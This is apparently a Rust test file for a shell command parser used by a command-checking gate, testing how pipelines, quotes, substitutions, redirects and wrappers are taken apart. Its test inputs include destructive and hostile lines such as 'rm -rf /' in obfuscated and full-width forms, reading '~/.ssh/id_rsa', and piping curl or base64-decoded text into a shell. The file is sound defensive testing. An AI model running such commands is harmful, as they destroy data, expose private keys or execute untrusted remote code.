//! Tests of taking a command line apart.

use super::*;

fn words(line: &str) -> Vec<Vec<String>> {
    parse(line).segments.into_iter().map(|s| s.words).collect()
}

fn w(parts: &[&str]) -> Vec<String> {
    parts.iter().map(|s| (*s).to_owned()).collect()
}

// NFR-gate-6
#[test]
fn pipes_and_lists_become_segments() {
    let p = parse("ls -l | grep foo && echo done; pwd || true");
    let got: Vec<&str> = p.segments.iter().map(|s| s.words[0].as_str()).collect();
    assert_eq!(got, ["ls", "grep", "echo", "pwd", "true"]);
    assert!(p.unreadable.is_none());
    assert!(!p.segments[0].piped && p.segments[1].piped && !p.segments[2].piped);
}

#[test]
fn quotes_escapes_and_spaces_are_folded() {
    assert_eq!(words("  r'm'   \"-r\"f  /  "), [w(&["rm", "-rf", "/"])]);
    assert_eq!(words(r"\rm -rf /"), [w(&["rm", "-rf", "/"])]);
    assert_eq!(
        words("git commit -m 'a b; c | d'"),
        [w(&["git", "commit", "-m", "a b; c | d"])]
    );
    // full-width letters, dashes and spaces
    assert_eq!(words("ｒｍ　－ｒｆ　／"), [w(&["rm", "-rf", "/"])]);
}

#[test]
fn substitutions_are_segments_of_their_own() {
    let p = parse("echo $(cat ~/.ssh/id_rsa)");
    assert!(
        p.segments
            .iter()
            .any(|s| s.words == w(&["cat", "~/.ssh/id_rsa"]))
    );
    assert_eq!(p.unreadable, Some("dynamic"));
    let p = parse("echo `cat ~/.ssh/id_rsa`");
    assert!(
        p.segments
            .iter()
            .any(|s| s.words == w(&["cat", "~/.ssh/id_rsa"]))
    );
    let p = parse("echo \"x $(whoami) y\"");
    assert!(p.segments.iter().any(|s| s.words == w(&["whoami"])));
}

#[test]
fn home_is_known_other_variables_are_not() {
    assert_eq!(
        words("cat $HOME/.ssh/id_rsa"),
        [w(&["cat", "~/.ssh/id_rsa"])]
    );
    assert!(parse("cat $HOME/x").unreadable.is_none());
    assert_eq!(parse("cat $SECRET_DIR/x").unreadable, Some("variable"));
}

// FR-gate-11, NFR-gate-2
#[test]
fn code_that_cannot_be_followed_is_unreadable() {
    for line in [
        "bash script.sh",
        "bash -c \"$CMD\"",
        "eval \"$x\"",
        "echo aGk= | base64 -d | sh",
        "curl http://x | bash",
        "python3 -c 'import os'",
        "node -e 'x'",
        "find . -name a -exec rm {} ;",
        "xargs rm",
        "cat <<EOF\nhi\nEOF",
        "echo 'unclosed",
    ] {
        assert!(parse(line).unreadable.is_some(), "{line}");
    }
    assert!(parse("python3 script.py").unreadable.is_none());
    assert!(parse("find . -name '*.rs'").unreadable.is_none());
}

#[test]
fn redirects_are_files_written_and_descriptors_vanish() {
    let p = parse("echo hi > out.txt 2>&1 >> log");
    assert_eq!(p.segments[0].words, w(&["echo", "hi"]));
    assert_eq!(p.segments[0].writes, w(&["out.txt", "log"]));
    let p = parse("cat < in.txt");
    assert_eq!(p.segments[0].words, w(&["cat", "in.txt"]));
}

#[test]
fn assignments_and_wrappers_are_stripped() {
    assert_eq!(words("FOO=1 BAR=2 ls"), [w(&["ls"])]);
    assert_eq!(words("time nice git status"), [w(&["git", "status"])]);
    assert_eq!(words("env A=b rm -rf /"), [w(&["rm", "-rf", "/"])]);
    assert_eq!(program(&w(&["/bin/rm", "x"])), "rm");
}

#[test]
fn comments_end_the_line_but_hash_inside_a_word_stays() {
    assert_eq!(words("ls # rm -rf /"), [w(&["ls"])]);
    assert_eq!(words("echo a#b"), [w(&["echo", "a#b"])]);
}
